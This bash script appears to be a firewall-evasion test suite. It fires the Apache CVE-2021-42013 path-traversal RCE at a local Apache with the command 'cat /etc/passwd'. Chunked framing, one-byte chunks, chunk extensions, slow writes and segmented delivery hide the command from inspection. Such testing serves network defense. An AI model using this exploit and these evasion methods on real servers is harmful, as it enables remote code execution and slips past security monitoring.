#!/bin/bash
# DIFFUSED CGI BODY suite (strict, TP): the CVE-2021-42013 RCE is fired via
# POST /cgi-bin/.../bin/sh, but the shell command body (`echo\ncat /etc/passwd`)
# is DIFFUSED over the transport: chunked framing, slow byte-by-byte body
# delivery, or segmented delivery — so the command bytes never appear
# contiguously in the request stream an NGFW inspects. Every case must execute
# and leak /etc/passwd (root:x: in the response).
set -u
DIR=test_diff
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

# chunked_frame <outfile> <spec> — writes a chunked Transfer-Encoding body to
# <outfile> from a space-separated list of chunk segments ("<seg>|<seg>|...").
# Each segment is a literal chunk; sizes are computed automatically. Written to
# a file (not captured) so the trailing "0\r\n\r\n" terminator survives.
chunked_frame() {
    local outfile="$1"; shift
    python3 - "$outfile" "$1" <<'PYEOF'
import sys
outfile, spec = sys.argv[1], sys.argv[2]
segments = spec.split("|")
out = b""
for s in segments:
    out += b"%x\r\n%s\r\n" % (len(s.encode()), s.encode())
out += b"0\r\n\r\n"
with open(outfile, "wb") as f:
    f.write(out)
PYEOF
}

# chunked_rce_file <name> <frame-file> [expect] — POST the RCE target with the
# chunked framing in <frame-file> appended raw after the headers.
chunked_rce_file() {
    local name="$1"; local frame="$2"; local expect="${3:-yes}"
    local log="$DIR/$name.log"
    {
        printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n' "$RCE_TARGET" "$PORT"
        cat "$frame"
    } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" "$expect"
}

evasion "1. Chunked framing of the RCE command body"
chunked_frame "$DIR/d1.frame" $'echo\n|cat /etc/passwd\n'
chunked_rce_file d1_chunked_line "$DIR/d1.frame" yes

chunked_frame "$DIR/d2.frame" $'e|c|h|o|\n|c|a|t| |/|e|t|c|/|p|a|s|s|w|d|\n'
chunked_rce_file d2_chunked_1byte "$DIR/d2.frame" yes

# chunk extensions + odd sizes (body still echo\ncat /etc/passwd\n)
python3 - "$DIR/d3.frame" <<'PYEOF'
import sys
with open(sys.argv[1], "wb") as f:
    f.write(b'5;x=1\r\necho\n\r\nd;y="z"\r\ncat /etc/pass\r\n4\r\nwd\n\n\r\n0\r\n\r\n')
PYEOF
chunked_rce_file d3_chunked_ext "$DIR/d3.frame" yes

evasion "2. Slow body delivery (command bytes spread over many writes)"
slow_rce d4_slow_body      "$RCE_BODY" 0.02 yes
slow_rce d5_slow_body_tiny "$RCE_BODY" 0.05 yes

evasion "3. Segmented body after fast headers"
seg_body() {
    {
        printf 'POST %s HTTP/1.1\r\nHost: localhost:%s\r\nContent-Length: %s\r\nConnection: close\r\n\r\n' "$RCE_TARGET" "$PORT" "${#RCE_BODY}"
        printf '%s' "$RCE_BODY"
    } | seg_send -s 4 -d 0.01 "$DIR/d6_seg_body.log" > "$DIR/d6_seg_body.log" 2>&1
    check d6_seg_body "$DIR/d6_seg_body.log" yes
}
seg_body

finish